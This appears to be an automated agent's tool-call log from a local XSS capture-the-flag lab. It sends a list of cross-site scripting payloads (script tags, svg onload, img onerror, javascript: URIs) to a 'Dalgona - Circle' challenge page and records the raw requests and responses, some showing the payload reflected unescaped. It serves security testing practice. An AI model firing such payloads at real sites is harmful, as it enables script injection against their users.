# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5Ec5TICZ1xJUmMs5Uz7Iv6avg
- **Identifier**: probe_success_vectors

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 1200
max-requests: 30
method: GET
query: {}
redirect-times: 3
regexp-match: solution-text.{0,140}
runtime_id: a74a492d-6e41-4a1b-8c54-674ae2e4b8fd
timeout: 10
url: http://127.0.0.1:33082/page?name={{params(p)}}
variables:
    p:
        - <script>alert('XSS')</script>
        - <svg/onload=alert('XSS')>
        - <iframe src=javascript:alert('XSS')>
        - <body onload=alert('XSS')>
        - <img src=1 onerror=alert('XSS')>
        - javascript:alert('XSS')
        - <a href=javascript:alert('XSS')>x</a>
        - eyJmbGFnIjoiWFNTIn0=
        - flag
        - ""
        - alert('XSS')
        - '''>'
        - '"><img src=x onerror=alert(''XSS'')>'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 921,
      "duration_ms": 206,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/new_circle.png\" alt=\"Start\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eLet the game begin. Good Luck\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~\n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n  24 |                     \n  25 |                 \u003c/form\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 209,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 921\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss7.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/new_circle.png\" alt=\"Start\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eLet the game begin. Good Luck\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2548836096.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 921\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss7.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/new_circle.png\" alt=\"Start\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eLet the game begin. Good Luck\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1076,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33082/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 936,
      "duration_ms": 214,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=\u003csvg/onload=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~\n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n  24 |                     \u003csvg/onload=alert('XSS')\u003e\n  25 |                 \u003c/form\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=\u003csvg/onload=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 205,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 936\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss7.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg/onload=alert('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-1156406939.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 936\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss7.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg/onload=alert('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1091,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33082/page?name=\u003csvg/onload=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=\u003ciframe src=javascript:alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003ciframe src=javascript:alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 216,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;iframe src=javascript:alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2157341725.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;iframe src=javascript:alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 292,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:33082/page?name=\u003ciframe src=javascript:alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=\u003cbody onload=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cbody onload=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 206,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;body onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3159650707.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;body onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 282,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:33082/page?name=\u003cbody onload=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=\u003cimg src=1 onerror=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cimg src=1 onerror=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;img src=1 onerror=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3240803791.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;img src=1 onerror=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 288,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:33082/page?name=\u003cimg src=1 onerror=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 934,
      "duration_ms": 198,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=javascript:alert('XSS')",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "solution-text.{0,140}",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~\n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n  24 |                     javascript:alert('XSS')\n  25 |                 \u003c/form\u003e\n"
      ],
      "regexp_valid": true,
      "request": "GET /page?name=javascript:alert('XSS') HTTP/1.1\r\nHost: 127.0.0.1:33082\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 203,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 934\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss7.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    javascript:alert('XSS')\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3215115188.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Fri, 11 Dec 2026 03:43:25 GMT\r\nContent-Length: 934\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png

... [truncated 12439 tokens, 77055 bytes and 1093 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2548836096.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:25 GMT
Content-Length: 921


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     
  25 |                 </form>


--- Request #2 ---
URL: http://127.0.0.1:33082/page?name=<svg/onload=alert('XSS')>
Path: /page?name=<svg/onload=alert('XSS')>
HTTPS: false
Status: 200
Size: 936 bytes
Duration: 214ms
request #2 packet (preview):
GET /page?name=<svg/onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-1156406939.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:25 GMT
Content-Length: 936


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg/onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     <svg/onload=alert('XSS')>
  25 |                 </form>


--- Request #3 ---
URL: http://127.0.0.1:33082/page?name=<iframe src=javascript:alert('XSS')>
Path: /page?name=<iframe src=javascript:alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 6ms
request #3 packet (preview):
GET /page?name=<iframe src=javascript:alert('XSS')> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2157341725.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;iframe src=javascript:alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Regexp Match: not found

--- Request #4 ---
URL: http://127.0.0.1:33082/page?name=<body onload=alert('XSS')>
Path: /page?name=<body onload=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 7ms
request #4 packet (preview):
GET /page?name=<body onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3159650707.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Regexp Match: not found

--- Request #5 ---
URL: http://127.0.0.1:33082/page?name=<img src=1 onerror=alert('XSS')>
Path: /page?name=<img src=1 onerror=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 9ms
request #5 packet (preview):
GET /page?name=<img src=1 onerror=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3240803791.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img src=1 onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Regexp Match: not found

--- Request #6 ---
URL: http://127.0.0.1:33082/page?name=javascript:alert('XSS')
Path: /page?name=javascript:alert('XSS')
HTTPS: false
Status: 200
Size: 934 bytes
Duration: 198ms
request #6 packet (preview):
GET /page?name=javascript:alert('XSS') HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-3215115188.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 11 Dec 2026 03:43:25 GMT
Content-Length: 934


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    javascript:alert('XSS')
                </form>
            </div>
        </div>
    </html>

Regexp Match [solution-text.{0,140}]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     javascript:alert('XSS')
  25 |                 </form>


--- Request #7 ---
URL: http://127.0.0.1:33082/page?name=<a href=javascript:alert('XSS')>x</a>
Path: /page?name=<a href=javascript:alert('XSS')>x</a>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 4ms
request #7 packet (preview):
GET /page?name=<a href=javascript:alert('XSS')>x</a> HTTP/1.1
Host: 127.0.0.1:33082
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-113737_pid1432122/temp/http-response-2524317500.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
